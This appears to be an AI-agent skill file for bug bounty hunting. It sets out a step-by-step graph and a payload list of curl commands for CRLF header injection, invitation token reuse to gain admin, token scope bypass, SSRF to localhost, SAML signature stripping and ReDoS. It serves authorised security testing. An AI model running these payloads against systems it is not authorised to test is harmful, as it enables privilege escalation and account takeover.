---
name: hunt-misc
description: Hunting skill for misc vulnerabilities. Built from 225 public bug bounty reports. Use when hunting misc on any target.
sources: github, hackerone_public
report_count: 225
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - URL patterns: /admin/*/transfer, /invitations/*, /partners/*/accept, /api/v*/repos/*/lfs/*, /-/settings/integrations/sentry, /api/v*/user/installations, /hooks/pre-receive/*, /reset-password?token=, /auth/saml/callback, /api/v*/packages/pypi/*
  - Response header signals: X-Request-Id, X-Shopify-Shop-Api-Call-Limit, X-GitLab-*
  - JS patterns: fetch('/internal/api/'), graphql { installations("scope": [], ...)
  - Tech stack signals: Ruby/Rack middleware, SAML SSO, PyPI proxy, Sentry integration, multi-role invitation systems

requires:
  - target serves web application with misc vulnerability surface
  - authenticated session or token for auth-testing steps
  - ability to send HTTP requests and capture responses

skip_if:
  - target is API-only (JSON responses)
  - target has no authentication mechanisms
  - all sensitive endpoints are properly hardened with correct scopes and validations

related_skills:
  hunt-ato: "Misc auth bugs often lead to account takeover"
  hunt-auth-bypass: "Session revocation and token scope issues"
  hunt-saml: "SAML parsing quirks are common misc auth bugs"
  hunt-business-logic: "Invitation and role logic overlaps"
  hunt-csrf: "Misc auth can bypass CSRF protections"
  hunt-xss: "CRLF/header injection leads to XSS"

## GRAPH

### 1. SCAN_TARGET
type: probe
action: Identify target URLs and signals
run: |
  curl -s "https://$TARGET/" | grep -E '/admin/.*/transfer|/invitations/|/partners/.*/accept|/api/v[0-9]/repos/.*/lfs/|/-/settings/integrations/sentry'
pass: "Relevant URL patterns found" → 2. CHECK_HEADERS
fail: "No target URL patterns detected" → 5. NOT_VULNERABLE
note: Scan homepage for hidden admin/invitation endpoints

### 2. CHECK_HEADERS
type: detect
action: Check for misc-relevant response headers
run: |
  curl -sI "https://$TARGET/$ENDPOINT" | grep -iE 'X-Request-Id|X-Shopify-2-Shop-Api-Call-Limit|X-GitLab-'
pass: "Interesting headers detected" → 3. PROBE_ROLE_BOUNDARIES
fail: "No relevant headers" → 5. NOT_VULNERABLE
note: Look for Ruby/Rack or GitLab-specific headers indicating misc surface

### 3. PROBE_ROLE_BOUNDARIES
type: probe
action: Test role/permission boundaries with unique markers
run: |
  # Baseline request
  curl -s -b "session=$SESSION_COOKIE" "https://$TARGET/api/v1/user/permissions"
  # Probed request with marker
  curl -s -b "session=$SESSION_COOKIE" -d "marker=$(openssl rand -hex 4)" "https://$TARGET/api/v1/admin/users"
pass: "Permission discrepancy detected" → 4. EXPLOIT_PRIMITIVE
fail: "Roles consistent across requests" → 5. NOT_VULNERABLE
note: Use random 8+ char markers; diff response bodies, not just status

### 4. EXPLOIT_PRIMITIVE
type: probe
action: Attempt exploitation using misc payload
run: |
  # CRLF injection test
  curl -v "https://$TARGET/$ENDPOINT" -H $'X-Custom: value\r\nSet-Cookie: attacker_session=1'
  # Invitation token reuse test
  curl -X POST "https://$TARGET/invitations/TOKEN/accept" -d '{"role":"admin"}'
  # PAT scope bypass test
  curl -H "Authorization: token ghp_READONLY" "https://$TARGET/api/v1/repos/org/private/actions"
pass: "Exploitation succeeded (state change observed)" → 6. WRITE_FINDING
fail: "All payloads blocked" → 5. NOT_VULNERABLE
note: Multiple payload attempts; success requires concrete action, not just header change

### 5. NOT_VULNERABLE
type: report
severity: none
action: "No misc vulnerability identified on target"
note: Document findings and move to next target

### 6. WRITE_FINDING
type: report
severity: Medium
title: "Misc vulnerability — $ACTION on $ENDPOINT"
evidence:
  - "Request/response showing permission bypass or state change"
  - "Screenshot or console output of exploited action"
  - "Relevant headers or markers used"
note: Upgrade severity to High if action grants admin access, exposes PII, or enables account takeover

## PAYLOADS

- CRLF injection: `curl -v "https://target.com/path" -H $'X-Custom: value\r\nInjected-Header: evil'`
- Header injection via query: `curl -v "https://target.com/login?return_to=%0d%0aSet-Cookie:%20session=attacker"`
- Invitation token reuse: `curl -X POST "https://target.com/invitations/TOKEN/accept" -d '{"role":"admin"}'`
- PAT scope bypass: `curl -H "Authorization: token ghp_READONLY" "https://target.com/api/v1/repos/org/private/actions"`
- SSRF via config URL: `curl -X PUT "https://target.com/api/v4/services/sentry" -d '{"api_url": "http://127.0.0.1:22}"}`
- SAML signature stripping: `curl -X POST "/saml/acs" -d "SAMLResponse=$(echo -e '<saml...>' | base64 -w0)"`
- ReDoS via URI parser: `ruby -e 'require "uri"; URI.parse("http://a.com?" + "a"*5000 + "##")'`

## VALIDATION

Before reporting, confirm ALL three:
1. The attacker can perform a concrete action (read PII, modify settings, escalate privileges, exfiltrate tokens)
2. The victim loses a real asset (data, account control, financial assets, credentials)
3. The exploit can be reproduced in 10 minutes from scratch with documented steps

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Soft-delete without session revocation | hunt-ato | Persistent access post-termination → PII exfil |
| Invitation token reuse | hunt-ato | Privilege escalation without identity verification |
| CRLF header injection + cache poisoning | hunt-cache-poison | Mass stored XSS across CDN |
| SAML signature bypass | hunt-saml | Admin ATO via SSO without password |
| PAT scope at issuance only | hunt-api-misconfig | Write access with read-only token |
| OAuth redirect_uri allowlist takeover | hunt-subdomain | Auth-code theft leading to account takeover |

## REFERENCES

- Sources: github, hackerone_public (225 reports)
- Original methodology derived from 225 public bug bounty reports
- Chains based on disclosed reports: Shopify Partners (2020-2022), GitLab cached-permissions (2021), GitHub PAT scope issues (2023)
- Payload patterns from Ruby/Rack CRLF, SAML XSW, and OAuth redirect_uri research
